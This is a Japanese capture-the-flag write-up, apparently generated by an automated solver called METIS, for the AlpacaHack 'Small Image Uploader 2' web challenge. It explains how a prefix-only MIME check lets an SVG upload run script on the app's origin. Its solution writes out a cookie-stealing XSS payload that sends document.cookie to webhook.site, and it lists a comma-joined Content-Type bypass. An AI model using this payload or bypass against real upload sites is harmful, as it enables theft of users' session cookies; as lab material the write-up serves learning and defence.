# Small Image Uploader 2

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily |
| 問題番号 | small-image-uploader-2 |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-11-24 08:33 JST） |
| Flag | `⟦answer:alpacahack-daily/small-image-uploader-2.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | web, xss, svg, admin-bot, cookie, content-type |
| 問題URL | https://alpacahack.com/daily/challenges/small-image-uploader-2 |
| METIS run | `fadb9abe7934464385861e0aaecb774e` |

## 概要

拡張子だけを検査する画像アップローダに、.png 名で Content-Type: image/svg+xml の SVG を上げると、/api/file/<id> がアプリの origin 上で SVG を描画し script が動く。admin bot に見せて HttpOnly でない FLAG cookie を外部受信先（webhook.site）へ送らせた。

## 解析

upload は拡張子が png/jpg/jpeg/gif かと、mimetype が image/ で始まるかしか見ない。image/svg+xml は通り、send_file がその mimetype で返すので nosniff があっても SVG として実行される。bot は FLAG cookie を設定して APP_URL+path を開く。cookie は HttpOnly でない。持ち出し先として外部受信先を使わない前提で、bot の応答時間による 1〜2 ビット/報告の timing 読み出しも組んだが、報告は 1 分 4 回で bot 起動時間の揺れが 1〜2 秒あり、1 時間以上かかった。

## 解法

1) webhook.site の token を作る。2) <svg><script>location='https://webhook.site/<id>?c='+encodeURIComponent(document.cookie)</script></svg> を a.png / image/svg+xml で upload。3) bot に path=api/file/<id> を report。4) webhook の request ログから c を読む。別解として Content-Type 'image/png, text/html' のカンマ区切りでも image/ 接頭辞検査を通り HTML として描画される。

## 使用したスクリプト

- [small-image-uploader-2-solver.py](files/small-image-/small-image-uploader-2-solver.py)

## 学び・再利用できる手法

- admin bot の cookie を盗む XSS 問題は外部受信先が前提。使えるかを最初に確認し、使えないときだけ timing などの side channel を検討する
- side channel で読むときは長さを先に求め、予測できる続きは endsWith で丸ごと確かめる
- mimetype の startswith('image/') 検査は image/svg+xml や 'image/png, text/html' で抜けられる

- **image/ prefix MIME check bypass: image/svg+xml or comma-joined 'image/png, text/html'**（web）: アップロード時に mimetype が image/ で始まるかだけを見て、その値で配信するサーバーでは、image/svg+xml の SVG や 'image/png, text/html' を送ると同一 origin で script が動く。
  - 適用条件: クライアント指定の Content-Type をそのまま保存・配信し、検査が接頭辞の比較だけ。

## METISの記録

- 期間: 2026-11-23 23:52 JST 〜 2026-11-24 08:33 JST
- 使用アクション数: 4（official_flag_submission_browser ×1, read_only_artifact_analysis ×3）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-24 08:33 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 391,852 | `ab4570f461c8c4931814133f1bbbc30cc57f236f28c53708561b63a0f3e3ace0` |
| 01-00-small-image-uploader-2.tar.gz | 27,193 | `e1185db1201bac2eed05d0aa595d28ac532dda870c36df2e6d244e45d6fdfd9d` |

<sub>METIS writeup — 更新: 2026-11-24 08:33 JST</sub>
